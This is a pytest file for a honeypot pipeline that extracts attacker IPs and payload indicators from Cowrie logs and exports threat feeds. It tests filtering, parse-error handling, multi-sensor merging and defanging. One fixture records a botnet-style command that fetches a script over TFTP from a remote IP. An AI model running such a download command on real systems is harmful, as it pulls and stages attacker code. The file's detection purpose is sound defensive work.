import gzip

from conftest import TARGET, emit
from scripts.common import NY_SSH, empty_state
from scripts.extract_iocs import extract
from scripts.export_feeds import export


def test_hygiene(tmp_path):
    def command(ip, session="", text="nvidia-smi", timestamp=f"{TARGET}T23:59:59.999999Z"):
        return dict(src_ip=ip, session=session, input=text, timestamp=timestamp,
                    eventid="cowrie.command.input")

    rows = [command(ip) for ip in ("127.0.0.1", "::1", "31.57.224.221", "10.0.0.5",
                                  "192.168.1.10", "100.64.0.1", "224.0.0.1", "invalid")]
    rows += [command("45.142.212.19", timestamp="2026-11-29T00:00:00Z"),
             command("45.142.212.20", "validation"), command("162.142.125.5"),
             command("45.142.212.21")]
    emit(tmp_path, "cowrie-hybrid", TARGET, rows)
    emit(tmp_path, "cowrie-hybrid", TARGET, [
        command("45.142.212.20", "validation", "touch /tmp/DASHBOARD_VALIDATION_20261128.bin"),
    ], "-second")
    state = empty_state()
    extract(TARGET, tmp_path, state)
    assert list(state["ips"]) == ["45.142.212.21"]
    assert state["days"][str(TARGET)]["hygiene"] == {
        "raw_events": 13, "excluded_noise": 11, "excluded_benign_scanners": 1, "parse_errors": 0
    }
    export(state, TARGET, tmp_path / "feeds")
    for feed in (tmp_path / "feeds").iterdir():
        assert "162.142.125.5" not in feed.read_text()


def test_bad_gzip_and_partial_jsonl(tmp_path, capsys):
    path = tmp_path / f"ollama-decoy-{TARGET}.jsonl.gz"
    path.write_bytes(b"invalid gzip")
    other = tmp_path / f"ollama-decoy-{TARGET}-other.jsonl.gz"
    with gzip.open(other, "wb") as handle:
        handle.write(b'\n{invalid}\n[]\n{"timestamp":"2026-11-28T00:00:00Z","src_ip":"45.142.212.20","rate_limited":true}\n')
    state = empty_state()
    extract(TARGET, tmp_path, state)
    assert state["ips"]["45.142.212.20"]["high_confidence"]
    assert state["days"][str(TARGET)]["hygiene"]["parse_errors"] == 3
    assert "warning: no docker-decoy logs" in capsys.readouterr().err


def test_new_york_joins_existing_feed_with_sensor_scoped_sessions(tmp_path):
    address = "45.142.212.21"
    command = {
        "src_ip": address, "session": "shared", "input": "nvidia-smi",
        "eventid": "cowrie.command.input", "timestamp": f"{TARGET}T01:00:00Z",
    }
    emit(tmp_path, "cowrie-hybrid", TARGET, [command])
    emit(tmp_path, NY_SSH, TARGET, [
        command,
        {**command, "session": "validation", "input": "touch DASHBOARD_VALIDATION_ny.bin"},
        {**command, "session": "validation"},
        {**command, "session": "407a20c08b7b"},
        {**command, "src_ip": "45.45.219.202", "session": "self"},
    ])
    state = empty_state()
    extract(TARGET, tmp_path, state)
    assert state["sensor_region"] == "Singapore and New York"
    assert set(state["ips"]) == {address}
    row = state["ips"][address]
    assert (row["hit_count"], row["session_count"]) == (2, 2)
    assert row["services"] == ["cowrie-ssh"]
    export(state, TARGET, tmp_path / "feeds")
    feed = (tmp_path / "feeds/high-confidence-ips-7d.txt").read_text()
    assert feed.splitlines().count(address) == 1


def test_payload_exports_keep_tftp_host_defanged(tmp_path):
    emit(tmp_path, NY_SSH, TARGET, [{
        "eventid": "cowrie.command.input", "timestamp": f"{TARGET}T01:00:00Z",
        "src_ip": "45.142.212.21", "session": "tftp-test",
        "input": "busybox tftp -g -r tftp.sh 103.153.68.126",
    }])
    state = empty_state()
    extract(TARGET, tmp_path, state)
    export(state, TARGET, tmp_path / "feeds")
    for suffix in ("json", "csv"):
        feed = (tmp_path / "feeds" / f"payload-delivery-7d.{suffix}").read_text()
        assert "tftp://103.153.68[.]126/tftp.sh" in feed
        assert "tftp://103.153.68.126" not in feed
